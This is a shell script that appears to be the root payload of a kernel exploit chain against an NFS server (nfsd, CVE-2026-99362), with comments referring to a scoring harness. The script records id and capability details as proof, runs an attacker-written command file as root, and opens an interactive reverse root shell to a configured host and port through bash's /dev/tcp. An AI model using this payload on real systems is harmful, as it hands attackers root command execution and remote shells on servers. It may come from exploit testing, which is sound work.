#!/bin/sh
# tf2_payload.sh -- installed as /srv/nfs/shared/x and run by the kernel
# usermodehelper spawned from the nfsd OOB chain (CVE-2026-99362).
#
# Three independent jobs, all optional except the first:
#   1. proof   : /srv/nfs/shared/p (id mode; the harness scores this file)
#   2. one-shot: /tmp/tf_cmd (attacker-written, world-readable) is run as root
#                and its output lands in /srv/nfs/shared/out -- useful because
#                the chain's post-trigger oops only leaves ~100 ms of life.
#   3. shell   : /tmp/tf_shell ("<host> <port>") gets an interactive root
#                shell.  The shell replaces this process, so the nfsd worker
#                waiting in call_usermodehelper_exec_work(UMH_WAIT_PROC) stays
#                blocked (the callback never returns -> no re-entry storm)
#                while the shell runs in its own kernel_thread context.
set +e

# Everything lives next to the helper, whatever the export path is: the
# kernel executes us with argv[0] == the configured command path.
D=$(dirname "$0")
PROOF="$D/p"
{
    id
    grep -E '^(Name|PPid|Uid|Gid|CapEff|NoNewPrivs|Seccomp):' /proc/self/status
    cat /proc/sys/kernel/random/uuid
} > "$PROOF" 2>/dev/null
cp "$PROOF" /tmp/p 2>/dev/null

if [ -r /tmp/tf_cmd ]; then
    /bin/sh /tmp/tf_cmd > "$D/out" 2>&1
    chmod 644 "$D/out" 2>/dev/null
fi

# Callback address: the harness writes it into the export (generic, no root
# action on the attacker side); /tmp/tf_shell stays as the local fallback for
# a harness that runs on the server itself.
CFG="$D/.tf_shell"
if [ -r "$CFG" ]; then
    set -- $(cat "$CFG" 2>/dev/null)
    rm -f "$CFG" 2>/dev/null   # single use: no stale callback for the next run
elif [ -r /tmp/tf_shell ]; then
    set -- $(cat /tmp/tf_shell 2>/dev/null)
fi
if [ -n "$1" ] && [ -n "$2" ] && [ -x /bin/bash ]; then
    exec /bin/bash -c "exec /bin/bash -i >& /dev/tcp/$1/$2 0>&1"
fi
exit 0
